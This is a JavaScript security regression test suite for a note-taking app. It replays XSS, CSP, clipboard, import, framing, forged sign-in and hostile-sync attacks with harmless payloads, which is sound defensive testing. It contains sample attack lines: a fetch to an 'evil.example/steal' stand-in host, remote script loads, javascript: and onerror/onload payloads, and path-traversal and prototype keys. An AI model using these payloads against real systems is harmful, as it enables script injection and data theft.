/* Security regression tests: `npm run test:security`.
   Each one plays an attack against a local copy of the app with a harmless payload, and
   passes when nothing happens. Set LIBRETA_ROOT to run them against another checkout. */
'use strict';
const { chromium, serve, open, inspect } = require('./harness');
const { workspace, PAYLOADS, PNG, now } = require('./fixture');
const tests = [], test = (name, fn) => tests.push({ name, fn });
const eq = (a, b, what) => { if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what || 'mismatch'}: got ${JSON.stringify(a)}, expected ${JSON.stringify(b)}`); };
const ok = (v, what) => { if (!v) throw new Error(what); };
const none = (list, what) => ok(!list.length, `${what}: ${list.length} problem(s)\n      ` + [...new Set(list)].slice(0, 6).join('\n      '));
const wait = (p, ms) => p.waitForTimeout(ms);


/* Put records straight into the browser's stores, as if an attacker's file or another
   program had, then start the app on them. */
async function plant(page, w) {
  await page.evaluate(async w => {
    for (const k in w.settings) localStorage.setItem(k, w.settings[k]);
    localStorage.removeItem('libreta_settings_cleaned');
    await IDBData.clear('docs'); await IDBData.clear('tables');
    for (const d of w.docs) await Persist.putDoc(d);
    for (const t of w.tables) await Persist.putTbl(t);
  }, w);
}
/* Visit every screen and open every menu that shows user content. */
async function tour(page, found) {
  const look = async where => (await inspect(page)).forEach(p => found.push(where + ' → ' + p));
  const run = async (where, fn, arg) => { try { await page.evaluate(fn, arg); } catch (e) { if (!/Cannot read|null|undefined/.test(e.message)) found.push(where + ' threw ' + e.message.split('\n')[0]); } await wait(page, 60); await look(where); };
  for (const v of ['home', 'documents', 'calendar', 'tasks', 'databases']) await run(v, v => nav(v), v);
  for (const v of ['week', 'day', 'month']) await run('calendar ' + v, v => { nav('calendar'); calSetView(v); calSelectDay(dateStr(new Date())); }, v);
  await run('tasks by database', () => { nav('tasks'); setTaskGroupBy('db'); setTaskGroupBy('database'); });
  for (const v of ['tree', 'list', 'grid', 'cards']) await run('documents ' + v, v => { S.docView = v; nav('documents'); if (typeof setDocView === 'function') setDocView(v); }, v);
  await run('database page', () => openDbPage('t_1'));
  for (const id of ['d_2', 'd_3', 'd_4', 'd_1']) await run('page ' + id, id => nav('editor', id), id);
  const ev = `({currentTarget:document.querySelector('.view:not(.hidden)'),target:document.body,stopPropagation(){},preventDefault(){}})`;
  const menus = {
    'property editor': `S.props.forEach(p=>{openPropEditor(EV,p.id)})`, 'filters': `nav('documents');openFilterPop(EV,'documents');FILT.documents=collectFilterProps().slice(0,3).map(p=>({name:p.name,type:p.type,values:[...p.opts].slice(0,2)}));renderFilterPop();applyFilterScope('documents')`,
    'version history': `nav('editor','d_1');openVersionPanel()`, 'version preview': `getVersions('d_1').forEach(v=>previewVersion('d_1',v.ts))`, 'trash': `closeVersionPreview();closeVersionPanel();openTrashPanel()`,
    'settings': `closeTrashPanel();openCfg('page');openCfg('workspace')`, 'search': `closeCfg();document.getElementById('sb-search')&&(document.getElementById('sb-search').value='x');renderSearchResults('a');renderSearchResults('p')`,
    'move picker': `openTreeMenu(EV,'d_1');openMovePicker(EV,'d_2')`, 'hidden pages': `closeSbMenu();hideDoc(EV,'d_3');renderHiddenList()`, 'hover card': `_lhShow(document.body,'page:d_1');_lhShow(document.body,'url:https://example.com/a')`,
    'peek': `openDocPeek('d_4')`, 'column menus': `closeDocPeek();nav('editor','d_1');flattenBlocks(S.blocks).filter(b=>b.type==='database').forEach(b=>{idbColorMenu(EV,b.id);idbPropsMenu(EV,b.id);idbGroupMenu(EV,b.id);idbSortMenu(EV,b.id)})`,
    'filter menus': `{const b=flattenBlocks(S.blocks).find(b=>b.type==='database');idbOpenFilter(EV,b.id);DB.getTbl('t_1').columns.forEach(c=>{idbOpenFilter(EV,b.id);idbFilterPickCol(c.id)});b.filters=[{colId:'c_sel',op:'is',val:DB.getTbl('t_1').columns[2].options[0].l}];reRenderBlock(b.id)}`,
    'option editor': `{const b=flattenBlocks(S.blocks).find(b=>b.type==='database');b.filters=[];['c_st','c_sel','c_ms'].forEach(c=>{const row=DB.getTbl('t_1').rows[0];idbSelEditor({blockId:b.id,rowId:row.id,colId:c},{left:10,top:10,bottom:30,right:60});try{idbSelToggleEdit(0)}catch(e){}})}`,
    'row menu': `{const b=flattenBlocks(S.blocks).find(b=>b.type==='database');idbRowMenu(EV,b.id,DB.getTbl('t_1').rows[0].id)}`,
    'quick select': `closeAll();nav('documents');openDocSelDD(EV,'d_1',DB.getDoc('d_1').props[0].id)`,
  };
  for (const m in menus) await run(m, new Function(menus[m].replace(/EV/g, ev)));
  return found;
}
const HOSTILE_SETUPS = [];
for (let i = 0; i < PAYLOADS.length; i += 4) HOSTILE_SETUPS.push(PAYLOADS.slice(i, i + 4));

/* ── Script injection ── */
for (const [i, group] of HOSTILE_SETUPS.entries()) test(`stored records: hostile values in every field, every screen (${i + 1}/${HOSTILE_SETUPS.length})`, async t => {
  const a = await t.open(); let n = 0; const next = () => group[n++ % group.length];
  await plant(a.page, workspace(k => k + next(), { any: next, html: () => next() }));
  await a.page.reload(); await a.page.ready(); await wait(a.page, 300);
  const found = await tour(a.page, []);
  none(found, 'payloads got through'); none(a.errors, 'page errors');
  none(a.outside.filter(u => /evil/.test(u)), 'requests to the attacker');
  ok(await a.page.evaluate(() => DB.getDocs().length) >= 4, 'cleaning must not drop pages');
});
for (const [i, group] of HOSTILE_SETUPS.entries()) test(`display code escapes on its own, without the cleaner (${i + 1}/${HOSTILE_SETUPS.length})`, async t => {
  const a = await t.open(); let n = 0; const next = () => group[n++ % group.length];
  const w = workspace(k => k + next(), { html: () => next() });          // user-typed text only
  await a.page.evaluate(async w => {
    for (const k in w.settings) if (k !== 'folio_versions') localStorage.setItem(k, w.settings[k]);
    DB._docs = w.docs; DB._tbls = w.tables;
  }, w);
  none(await tour(a.page, []), 'payloads got through'); none(a.errors, 'page errors');
});
test('ordinary content is left exactly as it was', async t => {
  const a = await t.open();
  const words = ['Tom & Jerry', 'a < b > c', `it's "quoted"`, 'naïve — ünïcode 🎉', 'C:\\temp\\x', '50% off; $5', '<3', '&amp; literal', 'line\nbreak']; let n = 0;
  const rich = ['Hello <b>bold</b> <i>it</i> <u>u</u><br>line', 'x &lt; y &amp; z', '<span style="color:rgb(196, 84, 84)">red</span>', '<span style="background-color:rgba(201, 168, 76, 0.32)">hl</span>', '<span class="txt-grad txt-grad-sunset">g</span>', '<code>x</code> <del>d</del>',
    '<a class="mention" href="https://a.example/x?y=1&amp;z=2" target="_blank" rel="noopener noreferrer" data-url="https://a.example/x?y=1&amp;z=2" data-mid="m_1" contenteditable="false"><span class="mention-site">a</span><span class="mention-title">T</span></a>&nbsp;after', ''];
  const w = workspace(() => words[n++ % words.length], { html: () => rich[n++ % rich.length] });
  const r = await a.page.evaluate(w => {
    const diff = (x, y, p) => { if (typeof x !== 'object' || !x || !y) return Object.is(x, y) ? [] : [p + ': ' + JSON.stringify(x) + ' → ' + JSON.stringify(y)]; const ks = new Set([...Object.keys(x), ...Object.keys(y)]); return [...ks].flatMap(k => diff(x[k], y[k], p + '.' + k)); };
    const c = o => JSON.parse(JSON.stringify(o)); const out = [];
    w.docs.forEach(d => out.push(...diff(d, c(cleanDoc(c(d))), d.id))); w.tables.forEach(d => out.push(...diff(d, c(cleanTbl(c(d))), d.id)));
    for (const k in w.settings) if (k !== 'folio_versions') out.push(...diff(JSON.parse(w.settings[k]), JSON.parse(cleanSetting(k, w.settings[k])), k));
    return out;
  }, w);
  none(r, 'cleaning changed ordinary content');
});
test('clipboard: block data written by another website', async t => {
  const a = await t.open(); await a.page.evaluate(() => { const d = blankDoc(); d.title = 't'; d.blocks = [mkBlock('paragraph', 'text')]; DB.saveDoc(d); nav('editor', d.id); }); await wait(a.page, 800);
  const blocks = PAYLOADS.map(p => ({ id: p, type: 'paragraph', content: p })).concat([{ id: 'x', type: 'callout', icon: PAYLOADS[0], content: 'pasted-ok' }]);
  await a.page.evaluate(b => {
    const dt = new DataTransfer(); dt.setData('text/html', '<!--lib-blocks:' + btoa(unescape(encodeURIComponent(JSON.stringify(b)))) + '-->');
    document.querySelector('.view:not(.hidden) .bk[contenteditable]').focus();
    document.activeElement.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
  }, blocks);
  await wait(a.page, 300); none(await inspect(a.page), 'payloads got through');
  ok(await a.page.evaluate(() => S.blocks.some(b => b.content === 'pasted-ok')), 'the paste itself should still work');
});
test('text dragged in from another website', async t => {
  const a = await t.open(); await a.page.evaluate(() => { const d = blankDoc(); d.title = 't'; d.blocks = [mkBlock('paragraph', 'text')]; DB.saveDoc(d); nav('editor', d.id); }); await wait(a.page, 800);
  const r = await (await a.page.$('#view-editor .bk[contenteditable]')).boundingBox(), cdp = await a.ctx.newCDPSession(a.page);
  const data = { items: [{ mimeType: 'text/html', data: 'dropped <b>ok</b>' + PAYLOADS.join('') }, { mimeType: 'text/plain', data: 'dropped ok' }], dragOperationsMask: 17 };   // copy + move
  for (const type of ['dragEnter', 'dragOver', 'drop']) await cdp.send('Input.dispatchDragEvent', { type, x: r.x + 10, y: r.y + r.height / 2, data });
  await wait(a.page, 400); none(await inspect(a.page), 'payloads got through');
  eq(await a.page.evaluate(() => S.blocks[0].content), 'text', 'blocks only accept other blocks');
  // Should a browser insert the drop itself, the editor swaps in a cleaned copy.
  await a.page.evaluate(html => {
    const el = document.querySelector('#view-editor .bk[contenteditable]'); el.focus(); const dt = new DataTransfer(); dt.setData('text/html', html);
    el.dispatchEvent(new InputEvent('beforeinput', { inputType: 'insertFromDrop', dataTransfer: dt, bubbles: true, cancelable: true }));
  }, data.items[0].data);
  await wait(a.page, 400); none(await inspect(a.page), 'payloads got through');
  ok(/dropped/.test(await a.page.evaluate(() => S.blocks.map(b => b.content).join())), 'the cleaned text should be inserted');
});
test('backup import: hostile file', async t => {
  const a = await t.open(); let n = 0; const next = () => PAYLOADS[n++ % PAYLOADS.length];
  const w = workspace(k => k + next(), { any: next, html: next });
  const bundle = { app: 'libreta', docs: w.docs, tables: w.tables, cfg: Object.assign(JSON.parse(w.settings.folio_cfg), { linkPreviews: 'on' }), images: { [PAYLOADS[1]]: PNG, img_ok: 'data:text/html;base64,' + Buffer.from('<script>opener.__pwn()</script>').toString('base64') } };
  await a.page.setInputFiles('#import-file-input', { name: 'b.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(bundle)) });
  await a.page.click('#cfm-ok'); await wait(a.page, 800);
  eq(await a.page.evaluate(() => linkPreviewsOn()), false, 'a file must not turn link previews on');
  none(await tour(a.page, []), 'payloads got through');
});
test('exported web page carries no script', async t => {
  const a = await t.open(); let n = 0; const next = () => PAYLOADS[n++ % PAYLOADS.length];
  await a.page.evaluate(w => { DB.replaceAll(w.docs, w.tables); }, workspace(k => k + next(), { any: next, html: next }));
  const [dl] = await Promise.all([a.page.waitForEvent('download'), a.page.evaluate(() => publishPage('d_1'))]);
  const html = require('fs').readFileSync(await dl.path(), 'utf8');
  const p = await a.ctx.newPage(); await p.route('**/pub.html', r => r.fulfill({ contentType: 'text/html', body: html.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '') }));
  await p.goto(a.url + '/pub.html'); await wait(p, 300); none(await inspect(p), 'payloads got through'); ok(/Content-Security-Policy/.test(html), 'policy tag missing');
});
test('content security policy blocks inline, remote and javascript: code', async t => {
  const a = await t.open();
  const r = await a.page.evaluate(async () => {
    const s = document.createElement('script'); s.textContent = '__pwn()'; document.body.appendChild(s);
    const x = document.createElement('script'); x.src = 'https://evil.example/x.js'; document.body.appendChild(x);
    const l = document.createElement('a'); l.href = 'javascript:__pwn()'; document.body.appendChild(l); l.click();
    window.ev = false; setTimeout('window.ev=true', 0);
    let net = true; try { await fetch('https://evil.example/steal'); } catch (e) { net = false; }
    await new Promise(r => setTimeout(r, 200)); return { ran: window.__pwned, ev: window.ev, net };
  });
  eq(r, { ran: 0, ev: false, net: false }); none(a.outside.filter(u => /evil/.test(u)), 'requests to the attacker');
});

/* ── Files ── */
test('stored files cannot run as a page', async t => {
  const a = await t.open();
  const r = await a.page.evaluate(async () => {
    const mk = async (type, body) => { const id = await storeBlob(new Blob([body], { type })); return [srcFor(id), await (await IDB.get(id)).text(), body]; };
    const out = {};
    for (const [k, type, body] of [['html', 'text/html', '<script>opener.__pwn()<\/script>'], ['xhtml', 'application/xhtml+xml', '<html xmlns="http://www.w3.org/1999/xhtml"><script>1<\/script></html>'], ['svg', 'image/svg+xml', '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="9" height="9" onload="opener.__pwn()"><script>1<\/script><foreignObject/><a xlink:href="javascript:1"><rect width="9" height="9"/></a></svg>']]) {
      const [u, stored, orig] = await mk(type, body); const b = await (await fetch(u)).blob(); out[k] = { type: b.type, kept: stored === orig, body: await b.text() };
    }
    return out;
  });
  eq([r.html.type, r.xhtml.type, r.svg.type], ['application/octet-stream', 'application/octet-stream', 'image/svg+xml'], 'types');
  ok(r.html.kept && r.svg.kept, 'the original bytes must be kept'); ok(!/script|onload|foreignObject|javascript/i.test(r.svg.body) && /<rect/.test(r.svg.body), 'svg not cleaned: ' + r.svg.body);
});

/* ── Availability ── */
test('broken links do not stop the app', async t => { for (const h of ['#%', '#/doc/%E0%A4%A', '#/doc/__proto__', '#/db/constructor']) { const a = await t.open({ path: '/index.html' + h }); none(a.errors, h); eq(await a.page.evaluate(() => S.view === 'home' || S.view === 'databases'), true, h); } });
test('spreadsheet formulas cannot freeze the page', async t => {
  const a = await t.open();
  const r = await a.page.evaluate(() => {
    const val = (rows, r, c) => { const t0 = performance.now(); const v = gridCellValue({ rows }, r, c); return [v, performance.now() - t0]; };
    const chain = [['1']]; for (let i = 1; i < 60; i++) chain.push([`=A${i}+A${i}`]);
    const deep = '=' + '('.repeat(100000) + '1';
    const big = Array.from({ length: 300 }, () => ['1', '=SUM(A1:A300)']);
    return { huge: val([['1', '=SUM(A1:ZZZ999999999)']], 0, 0).concat(val([['1'], ['=SUM(A1:A999999999)']], 1, 0)), chain: val(chain, 59, 0), deep: val([[deep]], 0, 0), self: val([['=A1']], 0, 0)[0], big: big.map((_, i) => gridCellValue({ rows: big }, i, 1)).filter(v => v !== '300').length, ok: ['=SUM(A1:B1)', '=AVG(A1:B1)', '=MAX(A1:B1)-MIN(A1:B1)', '=(A1+B1)*2', '=COUNT(A1:B1)'].map(f => gridCellValue({ rows: [['2', '4', f]] }, 0, 2)) };
  });
  eq(r.ok, ['6', '3', '2', '12', '2'], 'formulas'); eq(r.chain[0], String(2 ** 59 > 1e15 ? Math.round(2 ** 59 * 1e6) / 1e6 : 0), 'chain'); eq(r.self, '#CYCLE'); eq(r.big, 0, 'an ordinary column of sums must still work');
  ok(r.chain[1] < 500 && r.huge[3] < 500 && r.deep[1] < 500, 'too slow: ' + JSON.stringify(r)); 
});
test('pages that contain each other, or nest absurdly deep', async t => {
  const a = await t.open();
  await a.page.evaluate(async () => {
    const mk = (id, parent) => { const d = blankDoc(); d.id = id; d.title = id; d.meta.parent = parent; return d; };
    for (const d of [mk('a', 'b'), mk('b', 'a'), mk('self', 'self'), mk('fine', '')]) await Persist.putDoc(d);
    let b = { id: 'z', type: 'toggle', content: 'x', open: true, children: [] }; for (let i = 0; i < 3000; i++) b = { id: 'z' + i, type: 'toggle', content: '', open: true, children: [b] };
    const deep = blankDoc(); deep.id = 'deep'; deep.blocks = [b]; DB.replaceAll(DB.getDocs().concat(['a', 'b', 'self', 'fine'].map(id => ({ id, meta: { parent: { a: 'b', b: 'a', self: 'self' }[id] } })), deep), []); await new Promise(r => setTimeout(r, 300));
  });
  await a.page.reload(); await a.page.ready(); none(a.errors, 'errors');
  eq(await a.page.evaluate(() => { nav('documents'); nav('editor', 'deep'); return [_collectSubtree('a', []).sort(), !!_dupTree('self', null, true), DB.getDocs().some(d => d.id === 'fine')]; }), [['a', 'b'], true, true]);
});

/* ── Privacy ── */
test('links are not sent to outside services unless previews are on, and private ones never', async t => {
  const add = (a, u) => a.page.evaluate(u => { const el = document.querySelector('.view:not(.hidden) .bk[contenteditable]'); el.focus(); insertMention(el, u); _lhShow(document.body, 'url:' + u); }, u);
  const start = async local => { const a = await t.open({ local }); await a.page.evaluate(() => { const d = blankDoc(); d.title = 't'; d.blocks = [mkBlock('paragraph', 'text')]; DB.saveDoc(d); nav('editor', d.id); }); await wait(a.page, 800); return a; };
  const off = await start({}); await add(off, 'https://example.com/page'); await wait(off.page, 400); eq(off.outside, [], 'previews off');
  ok(await off.page.evaluate(() => /example\.com\/page/.test(S.blocks[0].content)), 'the link itself is still added');
  const on = await start({ folio_cfg: '{"linkPreviews":"on"}' });
  for (const u of ['https://x.example/reset?token=abc', 'https://u:p@x.example/', 'http://192.168.1.5/a', 'http://intranet/a', 'https://x.example/#access_token=1', 'https://x.example/d/1aBcD2eFgH3iJkL4mNoP5qRsT/edit', 'https://x.example/f?X-Amz-Signature=1']) await add(on, u);
  await wait(on.page, 400); eq(on.outside, [], 'private links');
  await add(on, 'https://public.example/article'); await wait(on.page, 400); ok(on.outside.some(u => /corsproxy/.test(u)), 'previews on should look a public link up');
});

/* ── Framing ── */
test('the app refuses to run inside another site', async t => {
  const a = await t.open({ boot: false }); const p = await a.ctx.newPage();
  await p.route('**/evil.html', r => r.fulfill({ contentType: 'text/html', body: `<iframe src="${a.url}/index.html" style="width:900px;height:600px"></iframe>` }));
  await p.goto(a.url.replace('localhost', '127.0.0.1') + '/evil.html'); await wait(p, 1200);
  const f = p.frames()[1]; ok(/can’t run inside/.test(await f.evaluate(() => document.body.innerText)), 'no refusal shown'); eq(await f.evaluate(() => typeof DB), 'undefined', 'app code');
});

/* ── Sign-in ── */
const ME = { id: 'u-me', email: 'me@example.com' }, EVIL = { id: 'u-evil', email: 'attacker@example.com' };
const users = { 'tok-me': ME, 'tok-evil': EVIL };
const evilLink = x => `/index.html#access_token=tok-evil&refresh_token=r-tok-evil${x || ''}`;
const signedIn = p => p.evaluate(() => (Cloud.user ? Cloud.user.email : null));
const addNote = p => p.evaluate(async () => { const d = blankDoc(); d.title = 'my secret'; DB.saveDoc(d); await new Promise(r => setTimeout(r, 200)); });
const leaked = a => [...a.cloud].filter(([k, v]) => k.startsWith('u-evil/') && /my secret/.test(v)).length;
for (const [name, x] of [['sign-in link', ''], ['password-reset link', '&type=recovery']]) test(`forged ${name} does not sign you in to someone else's account`, async t => {
  const a = await t.open({ users }); await addNote(a.page);
  await a.page.goto('about:blank'); await a.page.go(evilLink(x)); await a.page.waitForSelector('#auth-gate');
  ok(/attacker@example\.com/.test(await a.page.innerText('#auth-gate')), 'must name the account'); eq(await a.page.evaluate(() => location.hash + location.search), '', 'token left in the address');
  await a.page.keyboard.press('Escape'); await a.page.ready(); await wait(a.page, 500);
  eq([await signedIn(a.page), leaked(a)], [null, 0]);
});
test('forged link pasted into an open tab, and while signed in', async t => {
  const a = await t.open({ users, local: { 'fake-main': 'tok-me' } }); await addNote(a.page); eq(await signedIn(a.page), ME.email);
  await a.page.evaluate(h => { location.hash = h; }, evilLink().split('#')[1]); await a.page.waitForSelector('#auth-gate'); await a.page.click('#auth-gate .ag-btn'); await wait(a.page, 300);
  eq([await signedIn(a.page), leaked(a), await a.page.evaluate(() => localStorage.getItem('fake-main'))], [ME.email, 0, 'tok-me']);
});
test('forged Google return (someone else\'s code) is refused', async t => {
  const a = await t.open({ users, path: '/index.html?code=tok-evil' }); await wait(a.page, 300);
  eq([await signedIn(a.page), await a.page.evaluate(() => location.search)], [null, '']);
});
test('a genuine Google sign-in still works and keeps nothing behind', async t => {
  const a = await t.open({ users }); a.page.evaluate(() => { Cloud.signIn(); }); await a.page.click('#ag-google'); await wait(a.page, 200);
  await a.page.go('/index.html?code=tok-me'); await a.page.ready();
  eq([await signedIn(a.page), await a.page.evaluate(() => Object.keys(sessionStorage).filter(k => /oauth/.test(k)))], [ME.email, []]);
});
test('Google is always asked to show the account picker', async t => {
  const a = await t.open({ real: true }); a.page.evaluate(() => { Cloud.signIn(); });
  const [req] = await Promise.all([a.page.waitForRequest(/\/auth\/v1\/authorize/), a.page.click('#ag-google')]);
  const q = new URL(req.url()).searchParams; eq([q.get('provider'), q.get('prompt'), !!q.get('code_challenge')], ['google', 'select_account', true]);
});
test('the sign-in screen only closes with its own button', async t => {
  const a = await t.open({ users }); a.page.evaluate(() => { Cloud.signIn().then(() => { window.closed_ = true; }); });
  await a.page.fill('#ag-email', 'me@example.com'); const size = a.page.viewportSize(), box = await a.page.locator('#ag-email').boundingBox();
  for (const [x, y] of [[8, 8], [size.width - 30, size.height / 2], [30, size.height / 2], [size.width / 2, size.height - 6]]) await a.page.mouse.click(x, y);
  await a.page.mouse.move(box.x + 40, box.y + 10); await a.page.mouse.down(); await a.page.mouse.move(20, box.y + 10); await a.page.mouse.up();   // selecting text, released outside
  await a.page.keyboard.press('Escape'); await wait(a.page, 200);
  eq([await a.page.inputValue('#ag-email'), await a.page.evaluate(() => !!window.closed_)], ['me@example.com', false], 'must stay open');
  await a.page.click('#ag-skip'); await wait(a.page, 200); eq(await a.page.evaluate(() => [!!document.getElementById('auth-gate'), !!window.closed_]), [false, true], '“Not now” must close it');
});
test('a link you asked for signs you in without a question', async t => {
  const a = await t.open({ users }); a.page.evaluate(() => { Cloud.signIn(); }); await a.page.fill('#ag-email', 'Me@Example.com'); await a.page.click('#ag-magic'); await a.page.waitForSelector('.ag-ok');
  await a.page.goto('about:blank'); await a.page.go('/index.html#access_token=tok-me&refresh_token=r'); await a.page.ready(); eq(await signedIn(a.page), ME.email);
  const b = await t.open({ users, local: { libreta_auth_pending: JSON.stringify({ email: ME.email, at: Date.now() }) }, path: evilLink(), boot: false }); await b.page.waitForSelector('#auth-gate .ag-btn'); ok(/attacker/.test(await b.page.innerText('#auth-gate')), 'waiting for my link must not let another account in');
});
test('landing page passes sign-in values on to the app', async t => {
  const a = await t.open({ users, boot: false }); await a.page.go('/landing/#access_token=tok-evil&refresh_token=r'); await a.page.waitForURL(/\/app\//); await a.page.waitForSelector('#auth-gate'); ok(/attacker/.test(await a.page.innerText('#auth-gate')), 'the app still has to ask');
});
test('error text in the address is not repeated to the user', async t => {
  const a = await t.open({ path: '/index.html#error=x&error_description=Call+0800+EVIL+to+unlock' }); ok(!/EVIL/.test(await a.page.innerText('body')), 'attacker text shown');
});
test('a second account on the same device does not receive the first one\'s notes', async t => {
  const setup = async () => { const a = await t.open({ users, local: { 'fake-main': 'tok-me' } }); await addNote(a.page); await wait(a.page, 1200); await a.page.evaluate(() => localStorage.setItem('fake-main', 'tok-evil')); await a.page.reload(); await a.page.waitForSelector('#auth-gate .ag-link'); return a; };
  const titles = a => a.page.evaluate(() => DB.getDocs().map(d => d.title).filter(Boolean));
  const no = await setup(); await no.page.click('#auth-gate .ag-btn'); await no.page.ready(); await wait(no.page, 400); eq([await signedIn(no.page), leaked(no), await titles(no)], [null, 0, ['my secret']], 'cancel');
  const rep = await setup(); await rep.page.click('#auth-gate [data-i="1"]'); await rep.page.ready(); await wait(rep.page, 400); eq([await signedIn(rep.page), leaked(rep), await titles(rep)], [EVIL.email, 0, []], 'remove');
  ok([...rep.cloud].some(([k, v]) => k.startsWith('u-me/rec/doc/') && /my secret/.test(v)), 'the first account must keep its copy');
  const mrg = await setup(); await mrg.page.click('#auth-gate [data-i="2"]'); await mrg.page.ready(); await wait(mrg.page, 400); ok(leaked(mrg) > 0 && (await titles(mrg)).length === 1, 'copy');
});

/* ── Sync ── */
test('hostile sync records are cleaned and cannot reach other keys or paths', async t => {
  let n = 0; const next = () => PAYLOADS[n++ % PAYLOADS.length]; const w = workspace(k => k + next(), { any: next, html: next }); const cloud = new Map(), later = new Date(Date.now() + 1000).toISOString();
  const recs = { kv: later, 'doc:../../x': later, 'doc:__proto__': later, 'evil:1': later, 'doc:d_swap': later }; w.docs.forEach(d => { recs['doc:' + d.id] = later; cloud.set(`u-me/rec/doc/${d.id}.json`, JSON.stringify(d)); }); recs['tbl:t_1'] = later;
  cloud.set('u-me/rec/tbl/t_1.json', JSON.stringify(w.tables[0])); cloud.set('u-me/rec/doc/d_swap.json', JSON.stringify(Object.assign({}, w.docs[0], { id: 'd_other' })));
  cloud.set('u-me/rec/kv.json', JSON.stringify(Object.assign({ 'fake-main': 'tok-evil', libreta_sync_mode: 'mono', libreta_workspace_dir: '/etc', folio_evil: 'x' }, w.settings)));
  cloud.set('u-me/rec/manifest.json', JSON.stringify({ v: 1, updatedAt: later, recs, deleted: {} }));
  const a = await t.open({ users, cloud, local: { 'fake-main': 'tok-me' } });
  eq(await a.page.evaluate(() => [localStorage.getItem('fake-main'), localStorage.getItem('libreta_sync_mode'), localStorage.getItem('libreta_workspace_dir'), localStorage.getItem('folio_evil'), !!DB.getDoc('d_other'), !!DB.getDoc('d_1')]), ['tok-me', null, null, null, false, true]);
  none(await tour(a.page, []), 'payloads got through'); none(a.errors, 'page errors');
});
test('a flood of realtime pulses causes few downloads', async t => {
  const a = await t.open({ users, local: { 'fake-main': 'tok-me' } }); await wait(a.page, 1500);
  const n = await a.page.evaluate(async () => { let n = 0; const g = window.__get; window.__get = p => { if (/manifest/.test(p)) n++; return g(p); }; for (let i = 0; i < 300; i++) { window.__pulse({ payload: { updatedAt: 'x' + i } }); if (i % 30 === 0) await new Promise(r => setTimeout(r, 50)); } await new Promise(r => setTimeout(r, 300)); return n; });
  ok(n <= 2, n + ' downloads');
});
test('signing out only affects this device', async t => {
  const a = await t.open({ users, local: { 'fake-main': 'tok-me' } }); await a.page.evaluate(() => { Cloud.signOut(); }); await wait(a.page, 500); await a.page.ready();
  eq(await a.page.evaluate(() => JSON.parse(localStorage.getItem('__log')).filter(x => /signOut/.test(x))), ['signOut:local']);
});

/* ── Everyday use, under the new rules and with the real sync library ── */
test('the app starts, edits, links and shows equations with no policy errors', async t => {
  const a = await t.open({ real: true, path: '/index.html' }); const blocked = []; a.page.on('console', m => { if (/Content Security Policy|Refused/.test(m.text())) blocked.push(m.text().slice(0, 160)); });
  await a.page.reload(); await a.page.ready(); await a.page.evaluate(() => { const d = blankDoc(); d.blocks = [mkBlock('paragraph', ''), Object.assign(mkBlock('math'), { content: 'x^2 < y' }), mkBlock('paragraph', '')]; DB.saveDoc(d); nav('editor', d.id); }); await wait(a.page, 900);
  await a.page.click('.view:not(.hidden) .bk[contenteditable]'); await a.page.keyboard.type('hello '); await a.page.keyboard.down('Control'); await a.page.keyboard.press('b'); await a.page.keyboard.up('Control'); await a.page.keyboard.type('bold');
  await a.page.evaluate(() => insertMention(document.activeElement, 'https://example.com/a')); await wait(a.page, 1200); await a.page.reload(); await a.page.ready(); await wait(a.page, 500);
  ok(/hello <b>bold<\/b>/.test(await a.page.evaluate(() => S.blocks[0].content)), 'formatting lost: ' + await a.page.evaluate(() => S.blocks[0].content)); ok(await a.page.evaluate(() => !!document.querySelector('.katex')), 'equation not shown');
  const [pop] = await Promise.all([a.ctx.waitForEvent('page', { timeout: 3000 }), a.page.click('.view:not(.hidden) a.mention')]); eq(await pop.evaluate(() => window.opener === null).catch(() => true), true, 'opener');
  none(blocked, 'blocked by the policy'); none(a.errors, 'page errors');
});
for (const p of ['landing', 'download']) test(`${p} page works under its policy`, async t => {
  const asset = n => ({ name: n, size: 5e6, browser_download_url: 'https://github.com/JosephDotDev/libreta-io/releases/download/v1/' + n });
  const a = await t.open({ boot: false, answer: r => /api\.github/.test(r.request().url()) ? r.fulfill({ headers: { 'access-control-allow-origin': '*' }, json: { tag_name: '<img src=x onerror=__pwn()>', html_url: 'javascript:__pwn()', assets: [{ name: 'Libreta_9.AppImage', browser_download_url: 'https://evil.example/x.AppImage' }, asset('Libreta_1.AppImage'), asset('Libreta_1.deb')] } }) : r.abort() });
  const blocked = []; a.page.on('console', m => { if (/Content Security Policy|Refused/.test(m.text())) blocked.push(m.text().slice(0, 160)); });
  await a.page.go(`/${p}.html`); await wait(a.page, 500); none(blocked, 'blocked'); none(a.errors, 'errors'); none(await inspect(a.page), 'payloads');
  const links = await a.page.evaluate(() => [...document.querySelectorAll('a')].map(x => x.href)); ok(links.some(h => /v1\/Libreta_1\.AppImage$/.test(h)), 'download link missing'); none(links.filter(h => /evil/.test(h)), 'links');
  ok(/© 20/.test(await a.page.innerText('#yr')), 'page script did not run');
});

(async () => {
  const only = process.argv[2], srv = await serve(), browser = await chromium.launch({ args: ['--disable-features=LocalNetworkAccessChecks'] }); let failed = 0; const list = tests.filter(t => !only || t.name.includes(only)), queue = list.slice();
  await Promise.all(Array.from({ length: Number(process.env.JOBS) || 4 }, async () => {
    for (let t; (t = queue.shift());) {
      const opened = [];
      try { await t.fn({ open: async o => { const a = await open(browser, srv.url, o); opened.push(a); return a; } }); console.log('  ok    ' + t.name); }
      catch (e) { failed++; console.log('  FAIL  ' + t.name + '\n      ' + String(e.message).slice(0, 1500)); }
      for (const a of opened) await a.ctx.close();
    }
  }));
  await browser.close(); srv.close();
  console.log(failed ? `\n${failed} of ${list.length} failed` : `\nAll ${list.length} passed`); process.exit(failed ? 1 : 0);
})();
